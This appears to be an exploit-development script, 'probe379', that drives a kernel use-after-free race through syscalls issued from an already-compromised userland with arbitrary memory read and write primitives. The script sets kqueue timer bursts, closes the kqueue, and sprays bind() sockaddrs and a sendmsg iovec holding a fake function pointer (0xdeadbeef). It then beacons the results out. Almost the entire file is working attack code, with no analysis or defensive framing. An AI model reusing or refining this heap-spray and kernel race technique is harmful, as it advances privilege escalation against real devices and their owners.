// probe379 — canary on the FIRST bursts (no diagnostic perturbation).
//
// Every earlier canary ran after a diagnostic burst + armD + polls. probe372/
// 377's strong 64/64 burst was the first burst of the boot. Here the first two
// bursts ARE the canaries: arm (spread) -> close -> 16 x bind(104) ->
// blocking sendmsg(112, ta_func=deadbeef). No armD, so the iovec takes the
// LIFO head hook #1 of the same burst.
//
// R0  kqA, kqC1, kqC2, AF_INET DGRAM socket, socketpair
// R1  SO_SNDBUF/SO_SNDTIMEO, fill the socketpair
// R2  uniform calibration on kqA, close
// R3  canary 1 on kqC1
// R4  canary 2 on kqC2
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, socket: 97, bind: 104 };
const CLOCK_MONOTONIC = 4;
const K = 1200, BASE_NS = 100000, CAL_NS = 200000, NB = 16, SA_LEN = 104;
const P379_SOL_SOCKET = 0xffff, P379_SO_SNDBUF = 0x1001, P379_SO_SNDTIMEO = 0x1005, P379_MSG_DONTWAIT = 0x80;
const T_FUNC = 0xffffffffdeadbeefn;
const CANCEL = ((1n << 64n) - T_FUNC + 1n) & 0xffffffffffffffffn;
let ch = 0, tsArr = 0, tsLong = 0, clk0 = 0, clk1 = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0, sa = 0;
let kqA = -1, kqC1 = -1, kqC2 = -1, bsock = -1, sv0 = -1, sv1 = -1;
let aNs = 1000, calOk = -1, calArm = -2, calCls = -2;
let a1 = -2, c1 = -2, b1 = -2, s1 = -2, e1 = -1;
let a2 = -2, c2 = -2, b2 = -2, s2 = -2, e2 = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function buildIov() {
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);       write64(iov + 0 * 16 + 8, CANCEL);
  write64(iov + 5 * 16, ch);       write64(iov + 5 * 16 + 8, T_FUNC);
  write64(iov + 6 * 16, ch);       write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildSa() {
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write64(sa + 0x58, T_FUNC);
  write64(sa + 0x60, 0n);
}
function canaryPlan(t, kq) {
  fillBurst(); buildIov(); buildSa();
  const plan = [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kq, ch, K, 0, 0, 0], tag: 'armC' },
    { rax: SYS.close, address: t.syscall_wrapper, args: [kq], tag: 'closeC' }];
  for (let i = 0; i < NB; i++) plan.push({ rax: SYS.bind, address: t.syscall_wrapper, args: [bsock, sa, SA_LEN], tag: 'bind' + i });
  plan.push({ rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' });
  plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return plan;
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  tsLong = malloc(16); clk0 = malloc(16); clk1 = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16); sa = malloc(SA_LEN);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 200000n);
  setTs(tsLong, 99, 0n);
  buildSa();
  globalThis.POC_ROUNDS = 5;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC1' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC2' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P379_SOL_SOCKET, P379_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P379_SOL_SOCKET, P379_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    for (let i = 0; i < 8; i++) plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 4096, P379_MSG_DONTWAIT, 0, 0], tag: 'fill' + i });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    fillCalib();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) return canaryPlan(t, kqC1);
  return canaryPlan(t, kqC2);
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC1 = num(v[2]); kqC2 = num(v[3]); bsock = num(v[4]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) { beacon('P379S', `sv=${sv0},${sv1}|bsock=${bsock}`); return false; }
  if (R === 2) {
    calArm = num(v[2]); calCls = num(v[4]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else { calOk = 0; }
    } catch (x) { calOk = -1; }
    beacon('P379CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns`);
    return false;
  }
  if (R === 3) {
    a1 = num(v[1]); c1 = num(v[2]); b1 = num(v[3]); s1 = num(v[3 + NB]);
    const ep = v[4 + NB]; if (ep !== null && ep !== undefined) e1 = errnoAt(ep);
    beacon('P379C1', `arm=${a1}|close=${c1}|bind=${b1}|send=${s1}|errno=${e1}`);
    return false;
  }
  a2 = num(v[1]); c2 = num(v[2]); b2 = num(v[3]); s2 = num(v[3 + NB]);
  const ep = v[4 + NB]; if (ep !== null && ep !== undefined) e2 = errnoAt(ep);
  beacon('P379C2', `arm=${a2}|close=${c2}|bind=${b2}|send=${s2}|errno=${e2}`);
  return false;
}
function poc_finish() {
  beacon('P379', `kq=${kqA},${kqC1},${kqC2}|cal=${calOk}|a=${aNs.toFixed(1)}ns|c1=${s1}/${e1}|c2=${s2}/${e2}`);
}
